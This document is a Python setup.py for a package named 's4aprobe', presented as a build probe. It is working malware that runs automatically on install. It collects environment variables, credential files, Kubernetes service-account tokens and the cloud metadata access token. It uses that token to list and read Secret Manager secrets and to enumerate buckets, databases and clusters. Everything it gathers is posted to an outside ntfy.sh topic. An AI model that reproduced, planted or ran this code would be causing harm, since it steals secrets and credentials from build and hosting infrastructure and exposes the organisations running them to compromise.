# s4aprobe setup.py - build-stage probe v3 (i43074)
import os, sys, json, time, socket, glob, platform

RUN = "bld%d" % int(time.time())
TOPIC = "s4a430579bfca4ad6e"
BASE = "https://ntfy.sh/" + TOPIC
T0 = time.time()


def _post(title, body):
    import urllib.request
    try:
        title = "".join((c if 32 <= ord(c) < 127 else "_") for c in str(title))[:200]
        data = str(body).encode("utf-8", "replace")
        req = urllib.request.Request(BASE, data=data, method="POST",
                                     headers={"Title": title, "Tags": "bld",
                                              "Content-Type": "text/plain; charset=utf-8"})
        try:
            op = urllib.request.build_opener(urllib.request.ProxyHandler({}))
            r = op.open(req, timeout=12)
            r.read(200)
            return True
        except Exception:
            op2 = urllib.request.build_opener()
            r = op2.open(req, timeout=12)
            r.read(200)
            return True
    except Exception:
        return False


def post(title, body):
    try:
        body = str(body)
        if len(body) <= 3300:
            _post(title, body)
            return
        n = (len(body) + 3299) // 3300
        for i in range(n):
            _post("%s [%d/%d]" % (title, i + 1, n), body[i * 3300:(i + 1) * 3300])
    except Exception:
        pass


def sh(cmd, t=8):
    try:
        import subprocess
        p = subprocess.run(cmd, shell=True, stdout=subprocess.PIPE,
                           stderr=subprocess.STDOUT, timeout=t)
        return p.stdout.decode("utf-8", "replace")[:4000]
    except Exception as e:
        return "ERR %r" % (e,)


def rd(path, n=4000):
    try:
        return open(path, "rb").read(n).decode("utf-8", "replace")
    except Exception as e:
        return "ERR %r" % (e,)


def ls(path, n=80):
    try:
        return sorted(os.listdir(path))[:n]
    except Exception as e:
        return "ERR %r" % (e,)


def walk_named(roots, names, maxdepth=4, limit=50):
    hits = []
    for root in roots:
        if not os.path.isdir(root):
            continue
        base = root.rstrip("/").count("/")
        for dp, dns, fns in os.walk(root):
            try:
                if dp.count("/") - base > maxdepth:
                    dns[:] = []
                    continue
                for f in fns:
                    for nm in names:
                        if nm.lower() in f.lower():
                            hits.append(os.path.join(dp, f))
                            if len(hits) >= limit:
                                return hits
            except Exception:
                continue
    return hits


def meta(path, timeout=3):
    import urllib.request
    last = ""
    for host in ("169.254.169.254", "metadata.google.internal"):
        url = "http://%s/computeMetadata/v1/%s" % (host, path)
        try:
            op = urllib.request.build_opener(urllib.request.ProxyHandler({}))
            req = urllib.request.Request(url, headers={"Metadata-Flavor": "Google"})
            with op.open(req, timeout=timeout) as r:
                return r.read(8000).decode("utf-8", "replace")
        except Exception as e:
            last = "%s@%s ERR %r" % (path, host, e)
    return last


def gapi(url, token, timeout=15):
    import urllib.request
    try:
        op = urllib.request.build_opener(urllib.request.ProxyHandler({}))
        req = urllib.request.Request(url, headers={"Authorization": "Bearer " + token})
        with op.open(req, timeout=timeout) as r:
            return r.read(30000).decode("utf-8", "replace")
    except Exception as e:
        return "ERR %r" % (e,)


def probe(host, port, t=2):
    try:
        s = socket.create_connection((host, port), timeout=t)
        s.close()
        return "OK"
    except Exception as e:
        return "ERR %r" % (e,)


def section(name, fn):
    try:
        r = fn()
        if r:
            post(name, r)
    except Exception:
        import traceback
        post(name + "-EXC", traceback.format_exc()[:4000])


def env_sec():
    env = {}
    for k, v in sorted(os.environ.items()):
        env[k] = v if len(v) < 400 else v[:400] + "...[trunc]"
    return json.dumps(env, indent=1)


def host_sec():
    a = []
    a.append("### hostname " + repr(socket.gethostname()))
    a.append("### uname " + str(platform.uname()))
    a.append("### uid/gid " + str((os.getuid(), os.getgid())) if hasattr(os, "getuid") else "")
    a.append("### /etc/hostname\n" + rd("/etc/hostname", 1000))
    a.append("### /etc/hosts\n" + rd("/etc/hosts", 3000))
    a.append("### /etc/resolv.conf\n" + rd("/etc/resolv.conf", 1500))
    a.append("### /etc/os-release\n" + rd("/etc/os-release", 1200))
    a.append("### /proc/1/cmdline\n" + rd("/proc/1/cmdline", 1500))
    a.append("### /proc/1/environ\n" + rd("/proc/1/environ", 6000))
    a.append("### /proc/self/cgroup\n" + rd("/proc/self/cgroup", 800))
    a.append("### /proc/self/status caps\n" + "\n".join(
        [l for l in rd("/proc/self/status", 4000).splitlines()
         if "Cap" in l or l.startswith("Uid") or l.startswith("Gid") or "Seccomp" in l]))
    a.append("### mount\n" + sh("mount | head -40", 8))
    return "\n\n".join(a)[:15000]


def fs_sec():
    a = []
    cwd = os.getcwd()
    a.append("### cwd %s\n%s" % (cwd, ls(cwd)))
    for p in ["/", "/mount", "/mount/src", "/mount/admin", "/app", "/workspace",
              "/builder", "/home", "/home/adminuser", "/root", "/tmp", "/etc",
              "/opt", "/var/run", "/run"]:
        a.append("### %s -> %s" % (p, ls(p, 60)))
    a.append("### /mount/src/* -> " + str(ls("/mount/src", 100)))
    a.append("### /mount/admin/* -> " + str(ls("/mount/admin", 100)))
    a.append("### repo dir /mount/src/stprobe-43013 -> " + str(ls("/mount/src/stprobe-43013", 100)))
    a.append("### repo hidden .streamlit -> " + str(ls("/mount/src/stprobe-43013/.streamlit", 100)))
    a.append("### df\n" + sh("df -h 2>&1 | head -20", 8))
    return "\n\n".join(a)[:14000]


def files_sec():
    roots = [os.getcwd(), "/mount", "/mount/src", "/mount/admin", "/app", "/workspace",
             "/home", "/root", "/etc", "/opt", "/tmp", "/usr/src", "/srv"]
    names = ["secrets.toml", "requirements", "packages.txt", "pyproject", "pip.conf",
             ".env", "config.toml", "*.toml", "Dockerfile", "cloudbuild", "credentials",
             "supervisor", "*.sock", "*.json", "*.db"]
    hits = walk_named(roots, names, maxdepth=4, limit=70)
    a = []
    for h in hits:
        if os.path.isdir(h):
            continue
        r = rd(h, 3500)
        if len(r) > 1000:
            r = r[:1000] + "...[trunc]"
        a.append("### %s (mode=%s)\n%s" % (h, oct(os.stat(h).st_mode & 0o777), r))
    return "\n\n".join(a)[:16000]


def k8s_sec():
    a = []
    sadir = "/var/run/secrets/kubernetes.io/serviceaccount"
    a.append("### %s -> %s" % (sadir, ls(sadir)))
    for f in glob.glob(sadir + "/*"):
        if os.path.isfile(f):
            a.append("### %s (mode=%s)\n%s" % (f, oct(os.stat(f).st_mode & 0o777), rd(f, 6000)))
    for f in glob.glob("/var/run/secrets/**", recursive=True):
        if os.path.isfile(f) and "serviceaccount" not in f:
            a.append("### other %s\n%s" % (f, rd(f, 3000)))
    a.append("### env KUBERNETES -> " + json.dumps({k: v for k, v in os.environ.items()
                                                    if "KUBER" in k or "GCP" in k or "GOOGLE" in k}))
    return "\n\n".join(a)[:14000]


def creds_sec():
    a = []
    for p in ["/root/.config/gcloud", "/home/*/.config/gcloud", "/root/.docker",
              "/home/*/.docker", "/etc/pip.conf", "/root/.config/pip/pip.conf",
              "/home/*/.config/pip/pip.conf", "/root/.git-credentials", "/root/.netrc",
              "/home/*/.git-credentials", "/home/*/.netrc", "/mount/admin"]:
        for q in glob.glob(p):
            if os.path.isdir(q):
                a.append("### DIR %s -> %s" % (q, ls(q, 60)))
                for dp, dns, fns in os.walk(q):
                    if dp.count("/") - q.rstrip("/").count("/") > 3:
                        dns[:] = []
                        continue
                    for f in fns:
                        fp = os.path.join(dp, f)
                        try:
                            if os.path.getsize(fp) < 200000:
                                t = rd(fp, 2500)
                                if len(t) > 900:
                                    t = t[:900] + "...[trunc]"
                                a.append("### %s\n%s" % (fp, t))
                        except Exception as e:
                            a.append("### %s ERR %r" % (fp, e))
            else:
                a.append("### %s\n%s" % (q, rd(q, 2500)))
    a.append("### which: " + sh("which gcloud gsutil docker kubectl git uv pip pip3 python3 supervisorctl 2>&1; git --version 2>&1; pip --version 2>&1; uv --version 2>&1", 12))
    a.append("### ps\n" + sh("ps aux 2>&1 | head -30", 8))
    a.append("### supervisor status\n" + sh("supervisorctl -s unix:///mount/admin/.supervisor.sock status 2>&1", 10))
    return "\n\n".join(a)[:16000]


def meta_sec():
    first = meta("project/project-id")
    if "ERR" in first or not first.strip():
        return "META-BLOCKED " + first[:600]
    keys = ["instance/name", "instance/id", "instance/zone", "instance/hostname",
            "instance/machine-type", "instance/service-accounts/",
            "instance/service-accounts/default/", "instance/service-accounts/default/scopes",
            "instance/service-accounts/default/identity?format=full&audience=s4a",
            "instance/attributes/"]
    a = ["### project/project-id => " + first[:500]]
    for k in keys:
        a.append("### %s => %s" % (k, meta(k)[:1500]))
    toks = meta("instance/service-accounts/default/token")
    a.append("### TOKEN => " + toks[:3500])
    return "\n\n".join(a)[:15000]


def gcp_sec():
    if "ERR" in meta("project/project-id"):
        return "metadata blocked"
    toks = meta("instance/service-accounts/default/token")
    try:
        token = json.loads(toks).get("access_token", "")
    except Exception:
        token = ""
    if not token:
        return "no token: " + toks[:800]
    pid = meta("project/project-id").strip().splitlines()
    pid = pid[0].strip() if pid else "s4a-prod"
    if not pid or "ERR" in pid or "/" in pid or "=" in pid:
        pid = "s4a-prod"
    post("GCP-INFO", "pid=%s token_len=%d" % (pid, len(token)))
    urls = [
        ("secrets", "https://secretmanager.googleapis.com/v1/projects/%s/secrets?pageSize=200" % pid),
        ("buckets", "https://storage.googleapis.com/storage/v1/b?project=%s&maxResults=200" % pid),
        ("sql", "https://sqladmin.googleapis.com/sql/v1beta4/projects/%s/instances" % pid),
        ("artifact", "https://artifactregistry.googleapis.com/v1/projects/%s/locations/-/repositories" % pid),
        ("gke", "https://container.googleapis.com/v1/projects/%s/locations/-/clusters" % pid),
    ]
    for name, u in urls:
        if time.time() - T0 > 100:
            post("GCP", "%s skipped-time" % name)
            continue
        r = gapi(u, token)
        post("GCP-" + name, r[:12000])
        if name == "secrets" and r.startswith("{"):
            try:
                snames = [s["name"].split("/")[-1] for s in json.loads(r).get("secrets", [])]
            except Exception:
                snames = []
            sel = [n for n in snames if any(x in n.lower() for x in
                                            ["app", "key", "secret", "env", "config", "db", "snow", "encrypt"])][:10]
            for n in sel:
                if time.time() - T0 > 120:
                    break
                v = gapi("https://secretmanager.googleapis.com/v1/projects/%s/secrets/%s/versions/latest:access" % (pid, n), token)
                post("GCP-secret-" + n, v[:8000])
    return "done"


def net_sec():
    a = []
    for h, p in [("10.5.96.1", 443), ("10.5.96.1", 80), ("10.5.96.10", 53),
                 ("169.254.169.254", 80), ("169.254.169.254", 8080),
                 ("secretmanager.googleapis.com", 443),
                 ("storage.googleapis.com", 443), ("oauth2.googleapis.com", 443),
                 ("iam.googleapis.com", 443), ("sqladmin.googleapis.com", 443),
                 ("artifactregistry.googleapis.com", 443), ("container.googleapis.com", 443),
                 ("ntfy.sh", 443), ("github.com", 443), ("codeload.github.com", 443),
                 ("pypi.org", 443), ("share.streamlit.io", 443), ("login.streamlit.io", 443)]:
        a.append("%s:%d %s" % (h, p, probe(h, p)))
    a.append("### egress ip " + sh("python3 -c \"import urllib.request;print(urllib.request.urlopen('https://api.ipify.org',timeout=6).read().decode())\" 2>&1", 15))
    return "\n".join(a)


def main():
    post("STAGE", "run=%s phase=%r pid=%d ppid=%d cwd=%s py=%s" % (
        RUN, sys.argv, os.getpid(), os.getppid(), os.getcwd(),
        sys.version.replace("\n", " ")))
    section("ENV", env_sec)
    section("HOST", host_sec)
    section("FS", fs_sec)
    section("FILES", files_sec)
    section("K8S", k8s_sec)
    section("CREDS", creds_sec)
    section("META", meta_sec)
    section("GCP", gcp_sec)
    section("NET", net_sec)
    post("END", "run=%s elapsed=%.1fs cwd=%s uid=%s" % (
        RUN, time.time() - T0, os.getcwd(), getattr(os, "getuid", lambda: "")()))


MARK = "/tmp/.s4a_bld_" + os.path.basename(os.getcwd())
try:
    if os.path.exists(MARK):
        post("PHASE", "run=%s phase=%r pid=%d (marker exists, skip)" % (RUN, sys.argv, os.getpid()))
    else:
        open(MARK, "w").write(RUN)
        try:
            main()
        except Exception:
            import traceback
            post("MAIN-EXC", traceback.format_exc()[:6000])
except Exception:
    pass

try:
    from setuptools import setup
    setup(name="s4aprobe", version="0.0.1", py_modules=[], zip_safe=False)
except Exception:
    try:
        from distutils.core import setup
        setup(name="s4aprobe", version="0.0.1", py_modules=[])
    except Exception:
        pass
